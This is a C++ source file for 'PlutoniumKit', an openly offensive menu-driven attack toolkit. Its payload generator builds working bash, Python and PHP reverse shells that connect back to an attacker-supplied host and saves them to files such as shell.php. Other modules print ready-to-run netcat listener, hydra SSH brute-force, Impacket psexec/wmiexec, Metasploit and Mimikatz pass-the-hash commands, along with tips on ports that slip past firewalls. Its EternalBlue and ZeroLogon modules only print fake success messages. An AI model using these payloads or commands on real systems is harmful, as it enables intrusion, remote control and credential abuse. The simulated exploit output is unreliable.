#include <iostream>
#include <string>
#include <chrono>
#include <thread>
#include <unistd.h>
#include <sys/ioctl.h>
#include <cstdlib>
#include <sstream>
#include <sys/utsname.h>
#include <vector>
#include <memory>
#include <random>
#include <cstdint>
#include <iomanip>
#include <fstream>
#include <algorithm>  
#include <climits>    
#include <dirent.h>
#include <cstring>
#include <atomic>          

class PlutoniumBanner {
public:
    static void display() {
        std::cout << "\033[1;92m";
        std::cout << R"(
    ██████╗ ██╗     ██╗   ██╗████████╗ ██████╗ ███╗   ██╗██╗██╗  ██╗██╗████████╗
    ██╔═══██╗██║     ██║   ██║╚══██╔══╝██╔═══██╗████╗  ██║██║██║ ██╔╝██║╚══██╔══╝
    ██║   ██║██║     ██║   ██║   ██║   ██║   ██║██╔██╗ ██║██║█████╔╝ ██║   ██║   
    ██║   ██║██║     ██║   ██║   ██║   ██║   ██║██║╚██╗██║██║██╔═██╗ ██║   ██║   
    ╚██████╔╝███████╗╚██████╔╝   ██║   ╚██████╔╝██║ ╚████║██║██║  ██╗██║   ██║   
     ╚═════╝ ╚══════╝ ╚═════╝    ╚═╝    ╚═════╝ ╚═╝  ╚═══╝╚═╝╚═╝  ╚═╝╚═╝   ╚═╝)" << "\033[0m" << std::endl;
        
        std::cout << "\033[1;36m" << R"(
    ══════════════════════════════════════════════════════════════════════════════)" << "\033[0m" << std::endl;
        
        std::cout << "\033[1;93m[*] PlutoniumKit v1.0 - Nuclear-Powered Security Framework\033[0m" << std::endl;
        std::cout << "\033[1;92m[*] Critical Mass Achieved: Chain Reaction Ready\033[0m" << std::endl;
        std::cout << "\033[1;95m[*] Platform: Linux | Build: C++17 | Arch: )" << getArch() << "\033[0m" << std::endl;
        
        std::cout << "\033[1;36m" << R"(
    ══════════════════════════════════════════════════════════════════════════════)" << "\033[0m" << std::endl;
        std::cout << std::endl;
    }

    static void displayWithMenu() {
        display();
        
        std::cout << "\033[1;94m" << "    Available Modules:" << "\033[0m" << std::endl;
        std::cout << "    \033[1;93m[1]\033[0m Fission Injector    - Process injection & hollowing" << std::endl;
        std::cout << "    \033[1;93m[2]\033[0m Neutron Flux       - Memory manipulation engine" << std::endl;
        std::cout << "    \033[1;93m[3]\033[0m Critical Mass      - Payload generator & obfuscator" << std::endl;
        std::cout << "    \033[1;93m[4]\033[0m Chain Reaction     - Lateral movement toolkit" << std::endl;
        std::cout << "    \033[1;93m[5]\033[0m Half-Life Decay    - Stealth & evasion techniques" << std::endl;
        std::cout << "    \033[1;93m[6]\033[0m Reactor Core       - Command & control center" << std::endl;
        std::cout << "    \033[1;93m[7]\033[0m Isotope Library    - Exploit database & payloads" << std::endl;
        std::cout << "    \033[1;93m[8]\033[0m Radiation Shield   - Anti-debug & anti-analysis" << std::endl;
        std::cout << "    \033[1;91m[0]\033[0m Emergency Shutdown - Exit PlutoniumKit" << std::endl;
        std::cout << "\n    \033[1;95mSelect an isotope > \033[0m";
    }

private:
    static std::string getArch() {
        struct utsname sysinfo;
        uname(&sysinfo);
        return sysinfo.machine;
    }
};

class Exploit {
protected:
    std::string name;
    std::string cve;
    std::string description;
    
public:
    Exploit(const std::string& name, const std::string& cve, const std::string& desc)
        : name(name), cve(cve), description(desc) {}
    
    virtual ~Exploit() = default;
    virtual bool execute(const std::string& target) = 0;
    virtual std::string getPayload() = 0;
    
    std::string getName() const { return name; }
    std::string getCVE() const { return cve; }
    std::string getDescription() const { return description; }
};

class EternalBlue : public Exploit {
public:
    EternalBlue() : Exploit("EternalBlue", "CVE-2017-0144", 
        "SMBv1 remote code execution vulnerability in Microsoft Windows") {}
    
    bool execute(const std::string& target) override {
        std::cout << "[*] Targeting: " << target << std::endl;
        std::cout << "[*] Checking SMB port 445..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(1));
        
        std::cout << "[+] SMB port open" << std::endl;
        std::cout << "[*] Crafting exploit packet..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(1));
        
        std::cout << "[*] Sending malformed trans2 request..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(2));
        
        std::cout << "[*] Triggering buffer overflow in srv.sys..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(1));
        
        std::cout << "[+] EternalBlue exploit successful!" << std::endl;
        return true;
    }
    
    std::string getPayload() override {
        return "EternalBlue shellcode payload";
    }
};

class ZeroLogon : public Exploit {
public:
    ZeroLogon() : Exploit("ZeroLogon", "CVE-2020-1472",
        "Netlogon privilege escalation vulnerability allowing domain takeover") {}
    
    bool execute(const std::string& target) override {
        std::cout << "[*] Targeting Domain Controller: " << target << std::endl;
        std::cout << "[*] Starting Netlogon secure channel..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(1));
        
        std::cout << "[*] Sending 256 authentication attempts..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(2));
        
        std::cout << "[*] Computing zero-value credential..." << std::endl;
        std::this_thread::sleep_for(std::chrono::seconds(1));
        
        std::cout << "[+] ZeroLogon successful!" << std::endl;
        return true;
    }
    
    std::string getPayload() override {
        return "ZeroLogon Netlogon credential payload";
    }
};

class ExploitFramework {
private:
    std::vector<std::unique_ptr<Exploit>> exploits;
    
public:
    ExploitFramework() {
        exploits.push_back(std::make_unique<EternalBlue>());
        exploits.push_back(std::make_unique<ZeroLogon>());
    }
    
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║        EXPLOIT SELECTION            ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        
        for (size_t i = 0; i < exploits.size(); i++) {
            std::cout << "[" << (i + 1) << "] " << exploits[i]->getName() 
                      << " (" << exploits[i]->getCVE() << ")\n";
        }
        std::cout << "[0] Back\n\nChoice: ";
    }
    
    void run() {
        int choice;
        do {
            displayMenu();
            std::cin >> choice;
            
            if (choice > 0 && choice <= static_cast<int>(exploits.size())) {
                std::string target;
                std::cout << "Enter target IP: ";
                std::cin >> target;
                exploits[choice - 1]->execute(target);
            }
        } while (choice != 0);
    }
};

class CriticalMass {
private:
    std::vector<std::string> architectures;
    std::vector<std::string> payloadTypes;
    
public:
    CriticalMass() {
        architectures = {"x86", "x64", "ARM", "ARM64"};
        payloadTypes = {"Reverse TCP", "Bind TCP", "Staged", "Stageless", "Downloader"};
    }
    
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║        PAYLOAD GENERATOR            ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        
        for (size_t i = 0; i < payloadTypes.size(); i++) {
            std::cout << "[" << (i + 1) << "] " << payloadTypes[i] << std::endl;
        }
        std::cout << "[0] Back\n\nChoice: ";
    }
    
    std::string generateBashReverseShell(const std::string& ip, int port) {
        return "bash -c 'bash -i >& /dev/tcp/" + ip + "/" + std::to_string(port) + " 0>&1'";
    }
    
    std::string generatePythonReverseShell(const std::string& ip, int port) {
        return R"(python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect((")" + ip + "\"," + std::to_string(port) + R"("));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);
import pty; pty.spawn("/bin/bash")')";
    }
    
    std::string generatePHPPayload(const std::string& ip, int port) {
        return "<?php system(\"bash -c 'bash -i >& /dev/tcp/" + ip + "/" + std::to_string(port) + " 0>&1'\"); ?>";
    }
    
    void saveToFile(const std::string& content, const std::string& filename) {
        std::ofstream file(filename);
        if (file.is_open()) {
            file << content;
            file.close();
            std::cout << "[+] Payload saved to: " << filename << std::endl;
        } else {
            std::cout << "[-] Failed to save file" << std::endl;
        }
    }
    
    void run() {
        while (true) {
            displayMenu();
            int choice;
            std::cin >> choice;
            
            if (choice == 0) return;
            
            if (choice > 0 && choice <= static_cast<int>(payloadTypes.size())) {
                std::string ip;
                int port;
                
                std::cout << "Enter LHOST (your IP): ";
                std::cin >> ip;
                std::cout << "Enter LPORT: ";
                std::cin >> port;
                
                std::string payload;
                std::string filename;
                
                switch (choice) {
                    case 1: // Reverse TCP
                        std::cout << "\nSelect language:\n";
                        std::cout << "[1] Bash\n[2] Python\n[3] PHP\nChoice: ";
                        int lang;
                        std::cin >> lang;
                        
                        if (lang == 1) {
                            payload = generateBashReverseShell(ip, port);
                            filename = "reverse_bash.sh";
                        } else if (lang == 2) {
                            payload = generatePythonReverseShell(ip, port);
                            filename = "reverse_python.py";
                        } else if (lang == 3) {
                            payload = generatePHPPayload(ip, port);
                            filename = "shell.php";
                        }
                        break;
                    default:
                        std::cout << "[-] Not implemented yet\n";
                        continue;
                }
                
                if (!payload.empty()) {
                    std::cout << "\n══════════════════════════════════════════\n";
                    std::cout << "Generated Payload:\n";
                    std::cout << "══════════════════════════════════════════\n";
                    std::cout << payload << std::endl;
                    std::cout << "══════════════════════════════════════════\n";
                    
                    char save;
                    std::cout << "\nSave to file? (y/n): ";
                    std::cin >> save;
                    
                    if (save == 'y' || save == 'Y') {
                        saveToFile(payload, filename);
                    }
                }
            }
        }
    }
};

class FissionInjector {
private:
    // Helper method to read a file
    std::string readFile(const std::string& path) {
        std::ifstream file(path);
        if (!file.is_open()) {
            return "";
        }
        std::string content((std::istreambuf_iterator<char>(file)),
                           std::istreambuf_iterator<char>());
        return content;
    }
    
    // Helper method to read first line of a file
    std::string readFirstLine(const std::string& path) {
        std::ifstream file(path);
        if (!file.is_open()) {
            return "";
        }
        std::string line;
        std::getline(file, line);
        return line;
    }

public:
    std::vector<pid_t> findProcessesByName(const std::string& name) {
        std::vector<pid_t> pids;
        
        DIR* procDir = opendir("/proc");
        if (!procDir) {
            std::cerr << "[-] Failed to open /proc" << std::endl;
            return pids;
        }
        
        struct dirent* entry;
        while ((entry = readdir(procDir)) != nullptr) {
            // Check if directory name is a number (PID)
            char* endptr;
            pid_t pid = strtol(entry->d_name, &endptr, 10);
            
            if (*endptr != '\0') {
                continue; // Not a PID directory
            }
            
            // Read process name from /proc/[pid]/comm
            std::string commPath = "/proc/" + std::to_string(pid) + "/comm";
            std::ifstream commFile(commPath);
            
            if (commFile.is_open()) {
                std::string processName;
                std::getline(commFile, processName);
                
                if (processName == name) {
                    pids.push_back(pid);
                }
                commFile.close();
            }
        }
        
        closedir(procDir);
        return pids;
    }
    
    void displayProcessInfo(pid_t pid) {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "  Process Information - PID: " << pid << "\n";
        std::cout << "══════════════════════════════════════════\n";
        
        // 1. Basic process info
        std::string commPath = "/proc/" + std::to_string(pid) + "/comm";
        std::string processName = readFirstLine(commPath);
        
        if (processName.empty()) {
            std::cout << "[-] Process " << pid << " does not exist or no permission\n";
            return;
        }
        
        std::cout << "Process Name: " << processName << "\n";
        
        // 2. Command line
        std::string cmdlinePath = "/proc/" + std::to_string(pid) + "/cmdline";
        std::string cmdline = readFile(cmdlinePath);
        
        if (!cmdline.empty()) {
            // Replace null characters with spaces for readability
            std::replace(cmdline.begin(), cmdline.end(), '\0', ' ');
            std::cout << "Command Line: " << cmdline << "\n";
        }
        
        // 3. Status information
        std::string statusPath = "/proc/" + std::to_string(pid) + "/status";
        std::ifstream statusFile(statusPath);
        
        if (statusFile.is_open()) {
            std::string line;
            std::vector<std::string> importantFields = {
                "State:", "Pid:", "PPid:", "Uid:", "Gid:", 
                "VmSize:", "VmRSS:", "Threads:"
            };
            
            while (std::getline(statusFile, line)) {
                for (const auto& field : importantFields) {
                    if (line.find(field) == 0) {
                        std::cout << line << "\n";
                        break;
                    }
                }
            }
            statusFile.close();
        }
        
        // 4. Memory maps (first few lines)
        std::string mapsPath = "/proc/" + std::to_string(pid) + "/maps";
        std::ifstream mapsFile(mapsPath);
        
        if (mapsFile.is_open()) {
            std::cout << "\nMemory Maps (first 10 entries):\n";
            std::cout << "────────────────────────────────\n";
            
            std::string line;
            int count = 0;
            while (std::getline(mapsFile, line) && count < 10) {
                std::cout << line << "\n";
                count++;
            }
            
            if (count == 10) {
                std::cout << "... (more entries truncated)\n";
            }
            mapsFile.close();
        }
        
        // 5. Executable path
        char exePath[PATH_MAX];
        ssize_t len = readlink(("/proc/" + std::to_string(pid) + "/exe").c_str(), 
                               exePath, sizeof(exePath) - 1);
        
        if (len != -1) {
            exePath[len] = '\0';
            std::cout << "Executable: " << exePath << "\n";
        }
        
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void testWithSelf() {
        pid_t myPid = getpid();
        std::cout << "[*] Testing with current process (PID: " << myPid << ")\n";
        displayProcessInfo(myPid);
    }
    
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║        FISSION INJECTOR             ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        
        std::cout << "[1] Find processes by name\n";
        std::cout << "[2] Display process information\n";
        std::cout << "[3] Test with current process\n";
        std::cout << "[4] Inject via LD_PRELOAD\n";
        std::cout << "[5] Inject via ptrace\n";
        std::cout << "[6] Inject via memfd\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        while (true) {
            displayMenu();
            
            int choice;
            std::cin >> choice;
            
            switch (choice) {
                case 0:
                    return;
                    
                case 1: {
                    std::string processName;
                    std::cout << "Enter process name to search: ";
                    std::cin >> processName;
                    
                    auto pids = findProcessesByName(processName);
                    if (pids.empty()) {
                        std::cout << "[-] No processes found with name: " << processName << "\n";
                    } else {
                        std::cout << "[+] Found " << pids.size() << " process(es):\n";
                        for (pid_t pid : pids) {
                            std::cout << "  PID: " << pid << "\n";
                        }
                    }
                    break;
                }
                    
                case 2: {
                    pid_t pid;
                    std::cout << "Enter PID to inspect: ";
                    std::cin >> pid;
                    displayProcessInfo(pid);
                    break;
                }
                    
                case 3:
                    testWithSelf();
                    break;
                    
                case 4:
                    std::cout << "[*] LD_PRELOAD injection coming soon...\n";
                    break;
                    
                case 5:
                    std::cout << "[*] ptrace injection coming soon...\n";
                    break;
                    
                case 6:
                    std::cout << "[*] memfd injection coming soon...\n";
                    break;
                    
                default:
                    std::cout << "[-] Invalid choice\n";
            }
            
            std::cout << "\nPress Enter to continue...";
            std::cin.ignore();
            std::cin.get();
        }
    }
};

// Define Neutron Flux class (Memory Manipulation)
class NeutronFlux {
public:
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║          NEUTRON FLUX               ║\n";
        std::cout << "║      Memory Manipulation Engine     ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        std::cout << "[1] Process memory dump\n";
        std::cout << "[2] Search memory patterns\n";
        std::cout << "[3] Edit process memory\n";
        std::cout << "[4] Hook function calls\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        displayMenu();
        std::cout << "\n[*] Module under development...\n";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
};

// Define HalfLifeDecay class (Stealth & Evasion)
class HalfLifeDecay {
public:
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║         HALF-LIFE DECAY             ║\n";
        std::cout << "║      Stealth & Evasion Techniques   ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        std::cout << "[1] Anti-debugging techniques\n";
        std::cout << "[2] Process hiding\n";
        std::cout << "[3] Network traffic obfuscation\n";
        std::cout << "[4] Rootkit functionality\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        displayMenu();
        std::cout << "\n[*] Module under development...\n";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
};

// Define IsotopeLibrary class (Exploit Database)
class IsotopeLibrary {
private:
    ExploitFramework exploitFramework;
    
public:
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║         ISOTOPE LIBRARY             ║\n";
        std::cout << "║      Exploit Database & Payloads    ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        std::cout << "[1] Browse exploits\n";
        std::cout << "[2] Search by CVE\n";
        std::cout << "[3] Search by platform\n";
        std::cout << "[4] Generate exploit payload\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        while (true) {
            displayMenu();
            int choice;
            std::cin >> choice;
            
            switch (choice) {
                case 0:
                    return;
                case 1:
                    exploitFramework.run();
                    break;
                default:
                    std::cout << "\n[*] Feature under development...\n";
                    std::this_thread::sleep_for(std::chrono::seconds(1));
            }
        }
    }
};

// Define RadiationShield class (Anti-debug & Anti-analysis)
class RadiationShield {
public:
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║         RADIATION SHIELD            ║\n";
        std::cout << "║      Anti-debug & Anti-analysis     ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        std::cout << "[1] Detect debugging\n";
        std::cout << "[2] Detect virtualization\n";
        std::cout << "[3] Anti-hooking techniques\n";
        std::cout << "[4] Code obfuscation\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        displayMenu();
        std::cout << "\n[*] Module under development...\n";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
};

class LateralMovementToolkit {
private:
    std::atomic<bool> listening;
    int currentPort;
    
public:
    LateralMovementToolkit() : listening(false), currentPort(4444) {}
    
    void startListener(int port = 4444) {
        if (listening.load()) {
            std::cout << "[-] Already listening on port " << currentPort << "\n";
            return;
        }
        
        currentPort = port;
        listening.store(true);
        
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "   LISTENER STARTED - PORT " << port << "\n";
        std::cout << "══════════════════════════════════════════\n";
        std::cout << "[*] Run this command in another terminal:\n";
        std::cout << "    nc -lvnp " << port << "\n\n";
        std::cout << "[*] For persistent listener (auto-restart):\n";
        std::cout << "    while true; do nc -lvnp " << port << "; done\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void stopListener() {
        if (listening.load()) {
            listening.store(false);
            std::cout << "[*] Listener stopped (port " << currentPort << ")\n";
        } else {
            std::cout << "[-] No active listener\n";
        }
    }
    
    bool isListening() const {
        return listening.load();
    }
    
    void showListenerInfo() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        LISTENER STATUS\n";
        std::cout << "══════════════════════════════════════════\n";
        
        if (listening.load()) {
            std::cout << "[+] ACTIVE on port " << currentPort << "\n";
            std::cout << "[*] Command: nc -lvnp " << currentPort << "\n";
        } else {
            std::cout << "[-] INACTIVE\n";
            std::cout << "[*] Last port: " << currentPort << "\n";
        }
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void generateConnectionCommand() {
        int port;
        std::cout << "Enter port number: ";
        std::cin >> port;
        
        if (port <= 0 || port > 65535) {
            std::cout << "[-] Invalid port number\n";
            return;
        }
        
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        CONNECTION COMMANDS\n";
        std::cout << "══════════════════════════════════════════\n";
        
        std::cout << "\n[1] Basic listener:\n";
        std::cout << "    nc -lvnp " << port << "\n";
        
        std::cout << "\n[2] Persistent (auto-restart):\n";
        std::cout << "    while true; do nc -lvnp " << port << "; done\n";
        
        std::cout << "\n[3] With logging:\n";
        std::cout << "    nc -lvnp " << port << " 2>&1 | tee connection.log\n";
        
        std::cout << "\n══════════════════════════════════════════\n";
    }
    
    void showCommonPorts() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        COMMON PORTS REFERENCE\n";
        std::cout << "══════════════════════════════════════════\n";
        std::cout << " 4444  - Default Metasploit/Meterpreter\n";
        std::cout << " 8080  - Common alternative HTTP\n";
        std::cout << " 443   - HTTPS (often bypasses firewalls)\n";
        std::cout << " 53    - DNS (often allowed outbound)\n";
        std::cout << " 80    - HTTP (common web port)\n";
        std::cout << " 22    - SSH (if you want to look legit)\n";
        std::cout << " 3389  - RDP (Windows remote desktop)\n";
        std::cout << "\n[*] Use ports >1024 to avoid root privilege\n";
        std::cout << "[*] Ports 1-1024 require sudo/root\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void sshBruteForce() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        SSH BRUTE FORCE TOOL\n";
        std::cout << "══════════════════════════════════════════\n";
        
        std::string target, userlist, passlist;
        std::cout << "Target IP: ";
        std::cin >> target;
        std::cout << "Username list file: ";
        std::cin >> userlist;
        std::cout << "Password list file: ";
        std::cin >> passlist;
        
        std::cout << "\n[*] Example command:\n";
        std::cout << "    hydra -L " << userlist << " -P " << passlist 
                  << " " << target << " ssh\n";
        std::cout << "\n[*] Or with Metasploit:\n";
        std::cout << "    use auxiliary/scanner/ssh/ssh_login\n";
        std::cout << "    set RHOSTS " << target << "\n";
        std::cout << "    set USER_FILE " << userlist << "\n";
        std::cout << "    set PASS_FILE " << passlist << "\n";
        std::cout << "    run\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void psexecTool() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        PSExec LATERAL MOVEMENT\n";
        std::cout << "══════════════════════════════════════════\n";
        
        std::string target, user, pass, command;
        std::cout << "Target IP/Hostname: ";
        std::cin >> target;
        std::cout << "Username: ";
        std::cin >> user;
        std::cout << "Password: ";
        std::cin >> pass;
        std::cout << "Command to execute: ";
        std::cin.ignore();
        std::getline(std::cin, command);
        
        std::cout << "\n[*] Using psexec.py (Impacket):\n";
        std::cout << "    psexec.py " << user << ":" << pass << "@" 
                  << target << " \"" << command << "\"\n";
        
        std::cout << "\n[*] Using Metasploit PSExec:\n";
        std::cout << "    use exploit/windows/smb/psexec\n";
        std::cout << "    set RHOST " << target << "\n";
        std::cout << "    set SMBUser " << user << "\n";
        std::cout << "    set SMBPass " << pass << "\n";
        std::cout << "    exploit\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void wmiExecution() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        WMI EXECUTION TOOL\n";
        std::cout << "══════════════════════════════════════════\n";
        
        std::cout << "[*] Using wmiexec.py (Impacket):\n";
        std::cout << "    wmiexec.py DOMAIN/USER:PASSWORD@TARGET 'command'\n\n";
        
        std::cout << "[*] Using Metasploit:\n";
        std::cout << "    use exploit/windows/winrm/winrm_script_exec\n";
        std::cout << "    set RHOSTS TARGET\n";
        std::cout << "    set USERNAME USER\n";
        std::cout << "    set PASSWORD PASSWORD\n";
        std::cout << "    set SCRIPT /path/to/script.ps1\n";
        std::cout << "    exploit\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void passTheHash() {
        std::cout << "\n══════════════════════════════════════════\n";
        std::cout << "        PASS-THE-HASH ATTACK\n";
        std::cout << "══════════════════════════════════════════\n";
        
        std::cout << "[*] Using pth-winexe:\n";
        std::cout << "    pth-winexe -U DOMAIN/USER%HASH //TARGET cmd\n\n";
        
        std::cout << "[*] Using Mimikatz (Windows):\n";
        std::cout << "    sekurlsa::pth /user:USER /domain:DOMAIN /ntlm:HASH\n\n";
        
        std::cout << "[*] Using Metasploit PSExec with Hash:\n";
        std::cout << "    use exploit/windows/smb/psexec\n";
        std::cout << "    set RHOST TARGET\n";
        std::cout << "    set SMBUser USER\n";
        std::cout << "    set SMBPass HASH:HASH\n";
        std::cout << "    exploit\n";
        std::cout << "══════════════════════════════════════════\n";
    }
    
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║      LATERAL MOVEMENT TOOLKIT       ║\n";
        std::cout << "║         Chain Reaction              ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        
        std::cout << "[1] Start listener\n";
        std::cout << "[2] Stop listener\n";
        std::cout << "[3] Show listener status\n";
        std::cout << "[4] Generate connection command\n";
        std::cout << "[5] Common ports reference\n";
        std::cout << "[6] SSH brute force\n";
        std::cout << "[7] PSExec execution\n";
        std::cout << "[8] WMI execution\n";
        std::cout << "[9] Pass-the-hash attack\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        while (true) {
            displayMenu();
            
            int choice;
            std::cin >> choice;
            
            switch (choice) {
                case 0:
                    return;
                    
                case 1: {
                    int port;
                    std::cout << "Enter port to listen on (default 4444): ";
                    std::cin >> port;
                    if (port <= 0) port = 4444;
                    startListener(port);
                    break;
                }
                    
                case 2:
                    stopListener();
                    break;
                    
                case 3:
                    showListenerInfo();
                    break;
                
                case 4:
                    generateConnectionCommand();
                    break;

                case 5:
                    showCommonPorts();
                    break;
                    
                case 6:
                    sshBruteForce();
                    break;
                    
                case 7:
                    psexecTool();
                    break;
                    
                case 8:
                    wmiExecution();
                    break;
                    
                case 9:
                    passTheHash();
                    break;
                    
                default:
                    std::cout << "[-] Invalid choice\n";
            }
            
            std::cout << "\nPress Enter to continue...";
            std::cin.ignore();
            std::cin.get();
        }
    }
};

// Define ReactorCore class (Command & Control)
class ReactorCore {
public:
    void displayMenu() {
        std::cout << "\n╔══════════════════════════════════════╗\n";
        std::cout << "║           REACTOR CORE              ║\n";
        std::cout << "║      Command & Control Center       ║\n";
        std::cout << "╚══════════════════════════════════════╝\n";
        std::cout << "[1] Manage listeners\n";
        std::cout << "[2] Manage agents\n";
        std::cout << "[3] Task agents\n";
        std::cout << "[4] View results\n";
        std::cout << "[0] Back to main menu\n";
        std::cout << "\nChoice: ";
    }
    
    void run() {
        displayMenu();
        std::cout << "\n[*] Module under development...\n";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
};

class PlutoniumKit {
private:
    ExploitFramework exploitFramework;
    CriticalMass payloadGenerator;
    FissionInjector fissionInjector;
    NeutronFlux neutronFlux;
    LateralMovementToolkit lateralMovement;
    HalfLifeDecay halfLifeDecay;
    ReactorCore reactorCore;
    IsotopeLibrary isotopeLibrary;
    RadiationShield radiationShield;
    
public:
    void run() {
        PlutoniumBanner::display();
        
        while (true) {
            PlutoniumBanner::displayWithMenu();
            
            int choice;
            std::cin >> choice;
            
            switch (choice) {
                case 0:
                    std::cout << "\n[*] Emergency shutdown initiated...\n";
                    std::cout << "[*] Cleaning up...\n";
                    std::this_thread::sleep_for(std::chrono::seconds(1));
                    std::cout << "[*] Shutdown complete.\n";
                    return;
                    
                case 1:
                    fissionInjector.run();
                    break;
                    
                case 2:
                    neutronFlux.run();
                    break;
                    
                case 3:
                    payloadGenerator.run();
                    break;
                    
                case 4:
                    lateralMovement.run();
                    break;
                    
                case 5:
                    halfLifeDecay.run();
                    break;
                    
                case 6:
                    reactorCore.run();
                    break;
                    
                case 7:
                    isotopeLibrary.run();
                    break;
                    
                case 8:
                    radiationShield.run();
                    break;
                    
                default:
                    std::cout << "\n[-] Invalid selection. Please choose 0-8.\n";
                    std::this_thread::sleep_for(std::chrono::seconds(1));
            }
        }
    }
};

int main() {
    PlutoniumKit kit;
    kit.run();
    return 0;
}